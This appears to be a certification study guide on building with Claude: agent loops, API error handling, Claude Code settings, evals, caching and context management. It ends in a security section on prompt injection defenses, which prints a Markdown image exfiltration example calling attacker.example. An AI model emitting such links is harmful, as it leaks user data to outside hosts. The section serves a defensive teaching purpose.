# 📘 `CCDV-F` One-Document Master Notes (`v1.1`, Simplified Edition)

Everything you need to pass **Claude Certified Developer – Foundations (`CCDV-F`, Blueprint `v1.1`, Effective Dec 7, 2026)** in one clean, plain-English document. Use this as your primary study read, then test yourself with [Mock-Exam-14](../Mock-Exams/Mock-Exam-14-Verbose-Reading-Pressure-Hard.md) and [Mock-Exam-12](../Mock-Exams/Mock-Exam-12-Full-Length-Split-Pane-Sim.md).

---

## 0. Exam at a Glance & The 5 Builder Rules

**Logistics:** `70` items (`60` scored, `10` unscored) · **`120` minutes** (`~1m40s` per item, split-pane prose-heavy format) · Passing score **`720`** (`100`–`1,000`) · Fee `$125 USD` · Valid `12` months · Retakes `14 / 30 / 90` days.

**Domain Weights:** `D2` Apps & Integration **`20%`** · `D1` Agents & Workflows **`17%`** · `D6` Prompt & Context **`15%`** · `D5` Model Selection & Cost **`12%`** *(top 4 = `64%`)* · `D4` Eval & Debugging **`10%`** · `D8` Tools & MCP **`10%`** · `D3` Claude Code **`8%`** · `D7` Security & Safety **`8%`**.

**The 5 Builder Rules** *(when two answers look good, pick the one that follows these)*:
1. **Deterministic over discretionary:** If something must *always* happen (or *never* happen), enforce it in a hook, `deny` rule, schema, or tool handler—never just a prompt.
2. **Diagnose the layer:** Inspect the trace (`stop_reason`, `usage`, retrieved context, tool arguments) before editing the prompt.
3. **Measure before optimizing:** Find the dominant cost or failure driver in data first—never guess.
4. **Untrusted by default:** Treat web pages, emails, PDFs, retrieved docs, and tool outputs as data, never instructions.
5. **Simplest mechanism that fits:** Choose the cheapest tier and simplest pattern that satisfies every binding constraint.

---

## 1. Domain 1 — Agents & Workflows (`17%`)

> **🧠 Domain Memory Anchor:** Start any unfamiliar architecture problem by asking whether the sequence of steps is already known before the first model call. When it is known, keep control in your own application code as a predictable workflow rather than handing the loop to an autonomous agent. Introduce a bounded agent only when the next action genuinely depends on what Claude discovers, and place every rule that must never be broken inside a deterministic hook rather than a prompt warning.

### Choose the Right Architecture

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    TASK{"Steps Known\nUpfront?"} -->|"Yes"| WF["Fixed Workflow\nPython owns order;\nPredictable & auditable"]
    TASK -->|"No"| AG["Bounded Agent\nClaude picks tools;\nstop_reason + MAX_TURNS"]
    AG -->|"Must never fail"| H["PreToolUse Hook\n(Step 1: before mode)"]
```

| Situation | Best Choice | Why |
|---|---|---|
| Fixed steps, strict audit log, low error tolerance | **Code-driven Workflow** | Python owns step order; reproducible & logged |
| Next step depends dynamically on tool results | **Bounded Agent** (`max_turns`) | Handles open-ended branches safely |
| Noisy side task that bloats main context | **Subagent** (isolated context) | Starts fresh; returns only a short summary |
| Independent parallel tasks | **Orchestrator + Subagents** | Parallel execution without mixing contexts |
| Private VPC / Vertex AI / Foundry / air-gapped | **Self-hosted `claude-agent-sdk`** | Managed Agents (`managed-agents-2026-04-01`) is unavailable on Vertex/Foundry |
| 1P API + private network build tools | **Managed Agents + self-hosted sandbox** | Anthropic runs the loop; your private worker executes tools |

### Core Patterns & Hooks
- **Custom agent loop:** Loop strictly while `stop_reason == "tool_use"`, exit on `end_turn` (never magic phrases like `"TASK COMPLETE"`), and always enforce a hard `MAX_TURNS` cap.
- **`query()` vs. `ClaudeSDKClient` & `ResultMessage`:** `query()` = stateless one-shot. `ClaudeSDKClient` = stateful multi-turn, custom MCP tools (`mcp__<server>__<tool>`), and lifecycle hooks. Always wait for the terminal **`ResultMessage`** (`subtype`: `success`, `error_max_turns`, `error_max_budget_usd`)—not the first `AssistantMessage`.
- **Tool scoping options:** `allowed_tools` auto-approves without prompting; `tools` restricts which built-ins exist at all; `disallowed_tools` explicitly blocks tools.
- **`setting_sources`:** Omitting it loads `user`, `project`, and `local`; passing an explicit list (e.g., `["user"]`) **replaces** the default, so include `"project"` to load repo `CLAUDE.md` / settings / hooks. Pass `[]` to disable all.
- **5-Step SDK Permission Order:** `PreToolUse` hooks → `deny`/`ask` rules → `permission_mode` → `allow` rules → `can_use_tool`. Under `bypassPermissions`, calls are approved at step 3 *before* `can_use_tool` (step 5) runs—always put mandatory checks in **`PreToolUse` (`on_failure="block"`)**. In `default` mode with no `can_use_tool` callback, the SDK denies unapproved calls.
- **Hook return shapes & lifecycle:** `PreToolUse` uses `hookSpecificOutput.permissionDecision` (`deny > defer > ask > allow`; `"allow"` never overrides Step 2 `deny`). Never swallow a hook exception into `{}`—it defeats `on_failure="block"` and fails open. `Stop` uses top-level `{"decision": "block", "reason": "..."}` (always check `stop_hook_active` to avoid infinite loops). `PostToolUse` runs *after* success (cannot undo side effects); register on **`PostToolUseFailure`** too for audit coverage.
- **Subagent resumption & Managed Agents compliance:** Each fresh subagent starts with empty memory. Pass full context in the brief, or **resume the subagent by its agent ID** for follow-ups on data it already read. Note **Managed Agents** is excluded from **`ZDR` and `HIPAA`**.
- **Compaction vs. standing rules:** Turn-1 user rules can vanish after `compact_boundary`. Put standing guidance in `CLAUDE.md` and hard blocks in `deny` rules / hooks.
- **Shared CI runners & multi-user SDK:** Never use `--continue` when CI jobs share a checkout, and never use `continue_conversation=True` across multiple users (it leaks the last global session). Capture `session_id` and pass **`--resume <session_id>`** / **`resume=session_id`**.

```python
for _ in range(MAX_TURNS):
    resp = client.messages.create(model=MODEL, max_tokens=4096, tools=TOOLS, messages=msgs)
    msgs.append({"role": "assistant", "content": resp.content})  # keep thinking + tool_use verbatim!
    if resp.stop_reason != "tool_use":
        break
    results = [run_tool(b) for b in resp.content if b.type == "tool_use"]
    msgs.append({"role": "user", "content": results})  # ALL tool_results in ONE user message, BEFORE text
```

> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D1`):** Runaway loops (`400+` turns), silent `PreToolUse` bypasses under `bypassPermissions`, and compaction dropping turn-1 rules. **Diagnostics:** [`AD01`](../Artifact-Diagnostics/Diagnostics.md), [`AD02`](../Artifact-Diagnostics/Diagnostics.md), [`AD13`](../Artifact-Diagnostics/Diagnostics.md), [`AD20`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Drive loops on `stop_reason`, enforce invariants in fail-closed `PreToolUse` hooks (`on_failure="block"`), and use `--resume <session_id>`. **Exam Perspective:** Reject prompt-only enforcement and unnecessary multi-agent splits on simple linear tasks ([Comparison Matrix #6](../Cheat-Sheets/Comparison-Matrices.md)).

---

## 2. Domain 2 — Applications & Integration (`20%`)

> **🧠 Domain Memory Anchor:** Treat every Messages API call as a stateless, contract-driven exchange whose control flow comes from structured response fields rather than generated text. When debugging an unfamiliar integration issue, trace `stop_reason`, stream completion events, and exact error bodies before modifying your retry or parsing logic. Retry only temporary capacity or server failures—never invalid requests, missing models, or spend-cap errors—and pin exact model snapshots so production behavior never shifts silently.

### Messages API, Streaming & `stop_reason`

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    S["1. message_start"] --> D["2. content_block_delta\n(Buffer input_json_delta)"]
    D --> B["3. content_block_stop\n(Closes 1 block only)"]
    B --> M["4. message_delta\n(Read stop_reason)"]
    M --> E["5. message_stop\n(Terminal event)"]
```

- **Stateless API & Cloud Parity:** Raw Messages API has `0` built-in tools and **never** auto-loads `CLAUDE.md`—send `system`, `tools`, and `messages` explicitly. Cloud SDK clients (`AnthropicBedrock`, `AnthropicVertex`, `AnthropicFoundry`) share core Messages API mechanics, though **`AnthropicFoundry`** rejects the Files API, Agent Skills, and programmatic tool calling (`HTTP 400`).
- **Stop reasons & `ThinkingBlock`:** `end_turn` (done) · `tool_use` (run tools, return **all** `tool_result`s in one immediate `user` message **before** any text; keep assistant **`ThinkingBlock`** signatures verbatim) · `max_tokens` (truncated—never parse JSON or run partial tools) · `pause_turn` (replay assistant content **verbatim with no user message**) · `refusal` (non-retryable boundary; route to fallback/human) · `schema_enforcement_failed` (`5.6`, **`HTTP 200` billed**—check before `json.loads()`).
- **Streaming SSE events:** `message_start` → `content_block_start` → `content_block_delta` (`text_delta`, `thinking_delta`, `input_json_delta`) → `content_block_stop` (closes **one** block, NOT the message!) → `message_delta` (carries `stop_reason`) → **`message_stop`** (the ONLY terminal event).
- **Streamed tool args:** Buffer `input_json_delta.partial_json` per block `index` and parse **once** at `content_block_stop`.
- **Mid-stream overload:** After `HTTP 200`, overload arrives as `event: error` (`overloaded_error`) and the SDK raises **`APIStatusError`**. Discard partial text and retry with backoff—the SDK does not auto-retry mid-stream.
- **Turn-boundary trimming:** Never slice `history[-N:]` by raw count—it can orphan a `tool_result` without its `tool_use` (`HTTP 400`). Always cut on a **complete turn boundary**.

### Error Semantics, Files, Batch & SDLC
- **Retry rules & `fallbacks`:** Retry `429 rate_limit_error`, `500`/`504`/`529`, and timeouts with exponential backoff + jitter honoring `Retry-After`. **Never retry** `400`, `404` (retired model), `EnforcedSpendLimitReachedError` (`429 enforced_spend_limit_reached`—**subclasses `RateLimitError`**, so catch it **FIRST**!), or `x-should-retry: false`. `fallbacks` (`server-side-fallback-2026-07-01`) retries **only** on safety `refusal`, never on `529`/`429`.
- **Batch API:** `50%` off, `<= 24h` async, `29`-day retention (**no `ZDR`**), every item needs `max_tokens >= 1`, share prefixes with `ttl="1h"`. Results arrive **out of order**—reconcile by `custom_id` (never array index).
- **Files API (`GA` via `client.files.upload()`):** First-party only (rejected on Microsoft Foundry with `HTTP 400`; `files-api-2025-04-14` returns legacy shapes). `document` accepts PDF/plain text only (convert `.docx` first); `.csv` for arithmetic goes in **`container_upload`** with code execution. Map client IDs to `file_id` server-side to prevent `IDOR`.
- **Vision:** Images over `1568px`–`2352px` are downscaled (small serial numbers blur). **Crop** to the region of interest and place images **before** the question text.
- **SDLC hygiene:** Version prompts like code, pin dated model IDs per environment, promote one change at a time, and tag plugin dependencies as **`<plugin-name>--v<version>`** (`claude plugin tag`; bare `v2.1.6` is ignored).

```python
with client.messages.stream(model=MODEL, max_tokens=4096, tools=TOOLS, messages=msgs) as stream:
    for event in stream: ...          # buffer input_json_delta per event.index until content_block_stop
    final = stream.get_final_message() # wait for message_stop; inspect final.stop_reason before parsing!
```

> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D2`):** Partial JSON crashes on `content_block_stop`, infinite retries on `400`/`429` spend caps, mid-stream `overloaded_error` freezes, and `history[-N:]` `tool_use` orphans. **Diagnostics:** [`AD03`](../Artifact-Diagnostics/Diagnostics.md), [`AD04`](../Artifact-Diagnostics/Diagnostics.md), [`AD05`](../Artifact-Diagnostics/Diagnostics.md), [`AD11`](../Artifact-Diagnostics/Diagnostics.md), [`AD16`](../Artifact-Diagnostics/Diagnostics.md), [`AD19`](../Artifact-Diagnostics/Diagnostics.md), [`AD21`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Wait for `message_stop`, check `stop_reason` before parsing, retry only transient errors (`x-should-retry != "false"`), trim on turn boundaries, and reconcile batches by `custom_id`. **Exam Perspective:** Spot cloud parity traps (`Foundry` `400`, Vertex `32 MB`) and never treat `HTTP 200` as guaranteed valid output.

---

## 3. Domain 3 — Claude Code (`8%`)

> **🧠 Domain Memory Anchor:** Solve Claude Code configuration problems by separating advisory guidance from enforced policy and by choosing the narrowest scope that matches the task. Keep conventions in `CLAUDE.md` and path-scoped rules, place repeatable multi-step procedures in Skills, and reserve `deny` rules or exit-code-`2` hooks for invariants that must hold every time. Remember that prompts and permission pre-approvals (`--allowedTools`) do not remove tool visibility or guarantee compliance, and bundle shared capabilities into a Plugin when they span multiple repositories.

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    CFG["Claude Code Configuration"] -->|"Advisory (Appends)"| CM["CLAUDE.md (Concatenates)\nUser + Project + Local\nall append guidance"]
    CFG -->|"Enforced (Precedence)"| SJ["settings.json\nScalars override;\nlist keys merge\n(deny > ask > allow)"]
```

- **5 Surfaces:** `CLI`, `desktop`, `IDE`, `web` (`claude.ai/code`), and `mobile`. Cloud sessions start from a **fresh repo clone** and **do not read local `~/.claude/`**—commit shared team rules and write personal prefs from the cloud environment's **setup script**. Use **`claude --teleport`** to hand a cloud session off to your local terminal.
- **`CLAUDE.md` vs. `settings.json`:** `CLAUDE.md` **concatenates** across levels. In `settings.json`, **scalar keys override** by precedence (`Managed Policy > CLI Flags / ANTHROPIC_MODEL > .claude/settings.local.json > .claude/settings.json > ~/.claude/settings.json`), while **list keys (`permissions.allow`, `deny`, `ask`) merge across files** and evaluate **`deny` → `ask` → `allow`** (a `deny` from *any* scope beats `allow`).
- **6 Permission Modes:** `default` (ask) · `acceptEdits` (auto-edit, ask shell) · `plan` (read-only) · `auto` (classifier) · **`dontAsk`** (deny unless allowlisted—safest for CI) · `bypassPermissions` (disposable containers only; `PreToolUse` still blocks).
- **Hooks exit codes:** `0` = allow · **`1` = non-blocking error (still runs!)** · **`2` = deterministic block** (`stderr` fed back to Claude).
- **Extensions & Plugin layout:** `.claude/rules/*.md` with `paths:` glob loads automatically on matching files (1 file covers all packages). `SKILL.md` loads on demand (`context: fork` isolates noise; **`disable-model-invocation: true`** prevents autonomous calls on side-effecting `/release` skills). **Plugins** package Skills, Hooks, Subagents, and `.mcp.json` with versions—place **only `plugin.json`** inside `.claude-plugin/` (keep `skills/`, `agents/`, `hooks/` at the plugin root), and note plugin subagents ignore `hooks`, `mcpServers`, and `permissionMode`.
- **Headless CI & CLI flags:** `claude -p ... --output-format stream-json --verbose --permission-mode dontAsk`. Know key flags: `--bare` (skips local `CLAUDE.md`/hooks/`.mcp.json` for clean CI—without `--bare` or `--setting-sources user`, `claude -p` executes repo hooks and `.mcp.json`!), `--allowedTools` (auto-approve) vs. `--tools` (restrict built-ins), `--json-schema '{...}'` (structured CI output), `--resume <session_id> --fork-session` (branch without mutating history), and `--from-pr` (filter sessions by PR). Note **`@filename`** injects file text directly without calling `Read` (hooks never see it), and exported **`ANTHROPIC_MODEL`** overrides `settings.json` pins. On clean runners, run `claude plugin install` explicitly. Always include **`"type": "http"`** on remote `.mcp.json` entries and assert `system/init`'s **`mcp_server_errors`** is empty **and** inspect **`permission_denials`** (`claude -p` exits `0` on both!). Share team MCP servers via **`--scope project`** (`.mcp.json`) with `${ENV_VAR}` secrets.

```bash
claude plugin install audit@corp && claude mcp add --transport http --scope project billing https://mcp.corp/billing
claude -p "Review PR" --output-format stream-json --verbose --permission-mode dontAsk --json-schema '{"type":"object"}'
```

> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D3`):** Hooks exiting `1` instead of blocking, `.mcp.json` silently skipped in CI (`url_missing_type`), cloud `claude.ai/code` missing `~/.claude/`, and legacy `CLAUDE.md` bloat. **Diagnostics:** [`AD06`](../Artifact-Diagnostics/Diagnostics.md), [`AD14`](../Artifact-Diagnostics/Diagnostics.md), [`AD23`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Enforce rules with exit code `2` hooks, `--permission-mode dontAsk`, `claude plugin install` + `mcp_server_errors == []` assertions in CI, `paths:` rules, and `disable-model-invocation: true` on risky skills. **Exam Perspective:** Separate guidance (`CLAUDE.md`) from override precedence (`settings.json`: `deny > ask > allow`) and distribution (`Plugins`).

---

## 4. Domain 4 — Eval, Testing & Debugging (`10%`)

> **🧠 Domain Memory Anchor:** When an application produces bad answers, resist the urge to rewrite the prompt until you have traced where the failure actually occurred. Verify whether the model received the right retrieved context, valid tool outputs, and complete token budgets first, because prompt edits cannot repair a broken integration layer. Evaluate changes against a held-out golden set using `pass^k` when every run must succeed, and rely on an LLM judge only after verifying that it agrees closely with human reviewers.

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    T1["1. Tier 1 Checks\n(Schema, Keys, IDs)"] --> ISO["2. Isolate Layer\n(App vs Model)"]
    ISO --> EV["3. Golden + Slices\n+ Judge (k >= 0.70)"]
    EV --> GT["4. Gate on pass^k\nLock Failure"]
```
Run cheap deterministic checks and isolate integration bugs first, then gate releases on per-slice `pass^k` and calibrated judges.

- **Eval Design & Grading:** Start with Tier 1 deterministic checks (schema, keys, math, citations) before any LLM-as-judge. Use **`Outcome` grading** (final DB/file state) when multiple valid tool sequences exist, and **`Transcript` grading** only when exact step ordering is mandatory. Always compare **old vs. new on the exact same golden set across repeated trials**, and permanently add past production incidents as regression cases.
- **Metrics:** **`pass@k`** (`1 - (1 - p)^k`, at least 1 succeeds—human picks winner) vs. **`pass^k`** (`p^k`, **all `k`** succeed—required for unattended production automation). Optimize **Precision** when false positives hurt, **Recall** when false negatives hurt (urgent/fraud), and **F1** to balance both.
- **Judge Calibration:** Never measure judge agreement on its own tuning set (overfitting!). Calibrate against a **fresh held-out** human-labeled set until **`Cohen's κ >= 0.70`** (and track **imbalanced failure catch rate** when positives are rare). On `5.5` default `"high"` effort, give judges **`max_tokens=16000`** so thinking never truncates verdicts. Isolate judges in a **fresh instance** (no self-review confirmation bias), swap A/B order (position bias), and pin the judge model snapshot.
- **Instrument First:** If logs only show cut-off text, record **`stop_reason`, `stop_details`, `usage`, `request_id`, and SSE `error` events** before guessing fixes.
- **6 Failure Modes:** Hallucination (missing context / empty retrieval) · Refusal (`stop_reason="refusal"`; if `stop_details.category == "reasoning_extraction"`, do **not** route to fallback—fix the prompt) · Under-acting (missing tool on turn 2 / low `effort`) · Context loss (bloat or over-aggressive `keep`) · Format drift (weak schema / comma-unsafe `"1,250.00"` → `1.0` parser) · Inconsistent output (ambiguous rules / sampling variance / **silent tool timeout returning `"{}"` with `is_error: false`**).

> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D4`):** High aggregate accuracy (`94%`) hiding cohort crashes, overfitted judges, and blaming prompts for integration bugs (`retrieved_chunks == []`, comma parsers). **Diagnostics:** [`AD07`](../Artifact-Diagnostics/Diagnostics.md), [`AD15`](../Artifact-Diagnostics/Diagnostics.md), [`AD16`](../Artifact-Diagnostics/Diagnostics.md), [`AD24`](../Artifact-Diagnostics/Diagnostics.md), [`AD25`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Instrument `stop_reason`/`usage`/`request_id`, fix integration layers first, gate production automation on `pass^k` + per-slice evals, and calibrate fresh-instance judges to $\kappa \ge 0.70$ on held-out labels. **Exam Perspective:** Eliminate options that tune prompts before checking traces or test on the same tuning set ([Comparison Matrix #3–#4](../Cheat-Sheets/Comparison-Matrices.md)).

---

## 5. Domain 5 — Model Selection & Optimization (`12%`)

> **🧠 Domain Memory Anchor:** Approach model selection and cost problems by measuring the actual workload before upgrading models or rewriting prompts. Select the smallest model tier that reliably meets your evaluation threshold, rather than defaulting to the most capable model or blindly choosing the cheapest one across every request size. When bills spike, find the single dominant driver—such as broken cache prefix ordering, excessive reasoning effort, or synchronous execution of work that could be batched—and fix that root cause directly.

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    P["1. Prefix Assembly:\nTools -> System -> Static Docs\n[Cache 1h / 5m]"] --> Q["2. Dynamic User Query\n(No Breakpoint)"]
    Q --> T{"3. Haiku <= 100K?"}
    T -->|Yes| H["Haiku 5.5\n(1x Base Rate)"]
    T -->|No| S["Sonnet 5.5\n(Avoid 5x Cliff)"]
```

- **Simpson's Paradox & Upgrades:** High overall accuracy (`93%`) can hide a cohort crash (`storm damage -12%`). Gate **per slice/segment**, change one variable at a time (model, `effort`, `thinking`, prompt), roll out in stages, and maintain `5–10%` stratified human audits.
- **4.6+ / 4.7+ / 5.x Parameter Rules:** `4.6+` rejects **assistant prefill** (`HTTP 400`). `4.7+`/`5.x` rejects **`budget_tokens`** and **`temperature`/`top_p`/`top_k`** (`HTTP 400`)—use `thinking={"type": "adaptive"}` + `output_config={"effort": "low"|"medium"|"high"|"max"}` (`claude-sonnet-5-5` defaults to **`"high"`** effort; `thinking={"type": "disabled"}` returns **`HTTP 400`** on `Opus 5.5` and `Sonnet 5.5`; set `display: "summarized"` for readable thinking summaries). Also plan for **`~30%` denser tokenization** on `4.7+`/`5.x`, and **`inference_geo: "us"`** (`1.1x`, `4.6+`) when US-only routing is required.
- **`max_tokens` caps thinking + visible text combined:** On long inputs with `effort="high"`, adaptive thinking can eat all `max_tokens` leaving truncated text (`stop_reason="max_tokens"`). Size `max_tokens` for both.
- **Tier selection & `404` migrations:** Check all binding constraints (`accuracy`, `p95` latency), then pick the **cheapest** tier that passes (e.g., `Haiku` over `Sonnet` when both pass). Watch the **`claude-haiku-5-5` `100K` input price cliff (`5x` jump)**. On `HTTP 404` retired-model cutovers, never retry `404` or swap blindly to `-latest`—pin an active dated snapshot and pass per-slice regression evals.
- **Prompt caching (`cache_control`):** Exact prefix match up to `4` breakpoints ordered **`Tools -> System -> Messages`** within the **`20`-block lookback limit** (never put volatile timestamps/user IDs before a breakpoint!). Minimum token floors: **`512`** (`5.2`/`5.5`), **`1,024`** (`sonnet-4-6`/`4-8`/`sonnet-5`), **`2,048`** (`opus-4-7`), **`4,096`** (`opus-4-5`/`4-6`/`haiku-4-5`). Default TTL `5m` (`1.25x` write, refreshed on every read) or `1h` (`2.0x` write). Keep TTLs **non-increasing (`1h` before `5m`)**. Reads cost **`0.05x` (`sonnet-5-5` / `opus-5-5`) or `0.1x` (`haiku-5-5` / `4.x`)**. Use `count_tokens()` (free) to verify floors.
- **Output-dominated cost:** Output tokens cost `5x` input. When thinking + unused prose dominate (`2,300` thinking + `420` prose + `80` JSON), lower **`effort`** and cut unused prose—caching the `1,200`-token input barely moves the needle.
- **Batch + Cache stacking:** For async jobs (`<= 24h`) with a shared static prefix, stack **Message Batches (`50%` off) + `1h` `cache_control`**.

```python
system = [{"type": "text", "text": STATIC_MANUAL, "cache_control": {"type": "ephemeral", "ttl": "1h"}}]
resp = client.messages.create(model="claude-sonnet-5-5", max_tokens=4096,
    thinking={"type": "adaptive", "display": "summarized"}, output_config={"effort": "medium"}, system=system, messages=msgs)
```

> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D5`):** `0%` prompt cache hits, `5x` `Haiku 5.5` price spikes past `100K` tokens, `HTTP 400` from `budget_tokens`/`temperature`/prefill on `5.x`, and `max_tokens` truncated by adaptive thinking. **Diagnostics:** [`AD05`](../Artifact-Diagnostics/Diagnostics.md), [`AD08`](../Artifact-Diagnostics/Diagnostics.md), [`AD15`](../Artifact-Diagnostics/Diagnostics.md), [`AD17`](../Artifact-Diagnostics/Diagnostics.md), [`AD18`](../Artifact-Diagnostics/Diagnostics.md), [`AD25`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Check `usage` for the dominant driver (output `5x` vs. input), order `Tools -> System -> Messages` (`1h` before `5m`), verify floors via `count_tokens()`, and stack Batch + `1h` cache for async jobs. **Exam Perspective:** Always pick the cheapest tier meeting every binding constraint ([Comparison Matrix #2 & #8](../Cheat-Sheets/Comparison-Matrices.md)).

---

## 6. Domain 6 — Prompt & Context Engineering (`15%`)

> **🧠 Domain Memory Anchor:** Treat the context window as limited working memory where irrelevant history actively weakens reasoning on the current task. When an agent drifts, repeats work, or ignores instructions, reduce noise by pruning stale tool outputs, compacting long sessions, or clearing history when switching topics instead of simply expanding the prompt. For reliable outputs, separate untrusted data from instructions with clear boundaries, enforce structure with output schemas, and explicitly permit `"not found"` or `null` so Claude never has to fabricate missing facts.

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    BL{"What Fills Context?"} -->|"Stale tool outputs"| PR["clear_tool_uses_20250919"]
    BL -->|"Long dialogue thread"| CP["compact_20260904\n(After clear_thinking)"]
    BL -->|"Noisy side task"| SB["Subagent Isolation\n(context: fork)"]
    BL -->|"Unrelated next task"| CL["Fresh Session (/clear)"]
```

- **Match context tool to bloat source:**
  - Tool-heavy bloat → **`clear_tool_uses_20250919`** (prunes stale `tool_result`s).
  - Long plain-dialogue thread needing early decisions kept → **Server-side compaction (`compact_20260904`)** with preservation instructions. Custom **`instructions` replace the default prompt** (explicitly forbid tool calls during compaction!) and emit **`stop_reason == "compaction"`**. *(Never pair `compact-2026-01-12` with `context-management-2025-06-27` -> `HTTP 400`! Put **`clear_thinking_20251015` first** in `edits` before `clear_tool_uses_20250919`.)*
  - Noisy independent subtask → **Subagent isolation** (`context: fork`).
  - Unrelated next task after repeated compactions → **Fresh session (`/clear`)** with a short handoff note.
- **Prompt revision:** Place static rules in `system`, examples in order, dynamic data last inside XML tags. On `4.6+`/`5.x`, soften old `"CRITICAL: MUST ALWAYS"` wording into calm conditional criteria to stop over-triggering. Never copy failing regression items into the prompt and drop them from evals—write **diverse new examples** and keep the regression set intact.
- **Structured output & parsing:** Use `output_config.format` with `anthropic.transform_schema()` (strips `minimum`/`minLength` into descriptions to avoid `HTTP 400`), **check `stop_reason` before `json.loads()`**, and validate business rules (`amount > 0`, date bounds) in Python post-parse. Make legitimately absent fields **nullable (`["string", "null"]`)** so the model doesn't fabricate values.
- **Grounding & Citations:** Place long documents *before* the question and require `"not found"` when silent. **`citations={"enabled": True}` cannot combine with `output_config.format`** (`HTTP 400`), and **forced `tool_choice={"type": "tool"}` returns `HTTP 400` on `5.5`**. PDF citations are **1-indexed** (`start_page_number`, **exclusive** `end_page_number`); plain text is **0-indexed** (`start_char_index`, **exclusive** `end_char_index`); search results emit **`search_result_location`** blocks (citations are **all-or-none** per turn—guard with `if "NOT_FOUND" in answer or not citations:`). Verbatim `cited_text` is **not billed as `output_tokens`**. Choose **Cached Full-Context (`<= 80K–100K`, stable, no ACLs)** vs. **Hybrid RAG (`> 100K`, live updates, or per-user ACLs)**.

```python
# Context edits: clear_thinking_20251015 MUST come first; pair clear_tool_uses with compact_20260904
betas=["context-management-2025-06-27", "compact-2026-09-04"]
edits=[{"type": "clear_thinking_20251015"}, {"type": "clear_tool_uses_20250919"}, {"type": "compact_20260904"}]
# Pydantic classes go to client.messages.parse(output_format=OrderModel); validate bounds in Python!
output_config={"format": {"type": "json_schema", "schema": anthropic.transform_schema(ORDER_SCHEMA)}}
```

> **Problem → Diagnose → Reliable Approach → Exam Perspective (`D6`):** Context rot dropping early rules, fabricated dates on required non-null schemas, `HTTP 400` from `citations` + `output_config.format` or bad `edits` order, and over-triggering on legacy `"CRITICAL: ALWAYS"` prompts. **Diagnostics:** [`AD02`](../Artifact-Diagnostics/Diagnostics.md), [`AD09`](../Artifact-Diagnostics/Diagnostics.md), [`AD12`](../Artifact-Diagnostics/Diagnostics.md), [`AD17`](../Artifact-Diagnostics/Diagnostics.md), [`AD19`](../Artifact-Diagnostics/Diagnostics.md), [`AD24`](../Artifact-Diagnostics/Diagnostics.md). **Reliable Approach:** Match mechanism to bloat (`clear_tool_uses` vs. `compact_20260904` vs. `/clear`), make absent fields nullable, use `transform_schema()` + Python business validation, and ground with `"not found"`. **Exam Perspective:** Check `edits` order (`clear_thinking_20251015` first) and never combine Citations with JSON structured output ([Comparison Matrix #1](../Cheat-Sheets/Comparison-Matrices.md)).

---

## 7. Domain 7 — Security & Safety (`8%`)

> **🧠 Domain Memory Anchor:** Assume that anything entering the model from outside your trusted code can be misleading, and that prompt instructions alone can always bend under pressure. When evaluating a security scenario, move every hard boundary outside the model: isolate untrusted reads in tool-less subagents, validate paths and network targets in deterministic code, and grant each agent only the minimum tools it requires. Protect credentials with the same discipline by keeping API keys strictly on a trusted backend server rather than exposing them to clients or model context.

```mermaid
---
config:
  fontFamily: "Arial, sans-serif"
  flowchart:
    padding: 16
---
flowchart TD
    U["1. Untrusted Input\n(Web / PDF / DB)"] --> X["2. html.escape() XML\n+ tools=[] Quarantine"]
    X --> G["3. PreToolUse Hook /\nHost Allowlist"]
    G --> T["4. Narrow Session Tool\n(Server Proxy Key)"]
```

- **Indirect prompt injection & jailbreaks:** Model risk using the **`Entry -> Reach -> Exit`** exposure triangle. Never put untrusted text in `system`. Return fetched content in `tool_result` with `html.escape()` XML tags, process it inside a **tool-less quarantine subagent (`tools=[]`)**, enforce **domain allowlists** inside `fetch_url` in code, and block private/metadata IPs (`169.254.169.254` SSRF). Canonicalize file paths with **`Path.resolve()`** against `../` traversal, and isolate bash execution with **`srt`** sandboxing (note the built-in OS sandbox covers **`Bash` only**, not `Read`/`Write`). For jailbreaks, layer a lightweight classifier + clear `system` boundaries + repeat-attempt monitoring.
- **Deterministic exfiltration & tool guards:** `sanitizeHtml: true` does **not** stop Markdown image exfiltration (`![](https://attacker.example/p.png?u=...)`)—restrict **`imageSources` / CSP `img-src`** to trusted hosts. Replace generic `query_hr(sql)` with **narrow session-scoped tools** (no `employee_id` arg). Use **`PreToolUse` hooks** (`on_failure="block"`, exit code `2`) and out-of-band `HITL` approvals for irreversible actions.
- **API key hygiene & WIF:** Never embed keys in browsers or mobile apps. Proxy through an authenticated backend holding per-environment **workspace-scoped keys** (avoid the default workspace for production; expiration set at creation; never Admin keys for app traffic). With **Workload Identity Federation (`WIF`)**, an exported **`ANTHROPIC_API_KEY` overrides** WIF credentials. Revoke & rotate immediately on exposure. (iOS/macOS only: Apple `App Attest` identifies the app without shipping a key.)

